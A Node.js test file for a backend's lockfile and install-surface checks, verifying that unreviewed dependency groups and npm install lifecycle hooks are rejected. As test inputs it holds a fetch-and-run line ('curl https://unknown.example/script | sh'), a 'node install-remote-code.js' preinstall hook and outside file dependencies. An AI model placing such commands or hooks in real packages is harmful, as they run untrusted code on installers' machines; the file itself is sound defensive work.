import test from 'node:test';
import assert from 'node:assert/strict';
import {assertBackendInstallSurface} from '../scripts/lockfile-install-surface.mjs';
import {validateBackendLockfile} from '../scripts/check-lockfile.mjs';

const manifest = () => ({name: '@matkonkurs/backend', version: '0.1.0',
  dependencies: {'@google/genai': '2.30.0'},
  scripts: {check: 'node --check src/generation-core.mjs', test: 'node --test'}});
const lockRoot = () => ({name: '@matkonkurs/backend', version: '0.1.0',
  dependencies: {'@google/genai': '2.30.0'}});

test('existing direct dependency surface and ordinary commands are permitted', () => {
  assert.equal(assertBackendInstallSurface(manifest(), lockRoot()), true);
  assert.equal(assertBackendInstallSurface({...manifest(), scripts: undefined}, lockRoot()), true);
});

test('unreviewed direct install dependency sections in either root fail closed', () => {
  for (const group of ['devDependencies', 'optionalDependencies', 'peerDependencies',
    'bundleDependencies', 'bundledDependencies']) {
    for (const location of ['manifest', 'lockfile']) {
      const m = manifest(), l = lockRoot();
      (location === 'manifest' ? m : l)[group] = {unexpected: 'file:../outside'};
      assert.throws(() => assertBackendInstallSurface(m, l),
        /Unreviewed backend .* dependency group/);
    }
  }
});

test('npm install and package lifecycle hooks cannot run from root backend scripts', () => {
  for (const lifecycle of ['prepublish', 'preprepare', 'prepare', 'postprepare',
    'preinstall', 'install', 'postinstall', 'prepublishOnly', 'prepack', 'postpack']) {
    const m = manifest();
    m.scripts[lifecycle] = 'curl https://unknown.example/script | sh';
    assert.throws(() => assertBackendInstallSurface(m, lockRoot()),
      /install lifecycle script/);
  }
});

test('malformed root and script metadata are rejected', () => {
  for (const bad of [null, [], 'text', 42]) {
    assert.throws(() => assertBackendInstallSurface(bad, lockRoot()), /root install metadata/);
    assert.throws(() => assertBackendInstallSurface(manifest(), bad), /root install metadata/);
    assert.throws(() => assertBackendInstallSurface({...manifest(), scripts: bad}, lockRoot()),
      /Invalid backend scripts/);
  }
});

const validLock = () => {
  const root = lockRoot();
  return {name: root.name, version: root.version, lockfileVersion: 3,
    packages: {'': root, 'node_modules/@google/genai': {version: '2.30.0',
      resolved: 'https://registry.npmjs.org/@google/genai/-/genai-2.30.0.tgz',
      integrity: `sha512-${Buffer.alloc(64, 7).toString('base64')}`}}};
};

test('full offline lockfile check allows reviewed root without npm installation', () => {
  assert.deepEqual(validateBackendLockfile(manifest(), validLock()),
    {directDependencies: 1, lockedPackages: 1});
});

test('full offline lockfile check rejects hidden root dependency and install hook', () => {
  const hidden = validLock();
  hidden.packages[''].optionalDependencies = {outside: 'file:../outside'};
  assert.throws(() => validateBackendLockfile(manifest(), hidden), /dependency group/);
  const poisoned = manifest();
  poisoned.scripts.preinstall = 'node install-remote-code.js';
  assert.throws(() => validateBackendLockfile(poisoned, validLock()), /lifecycle script/);
});
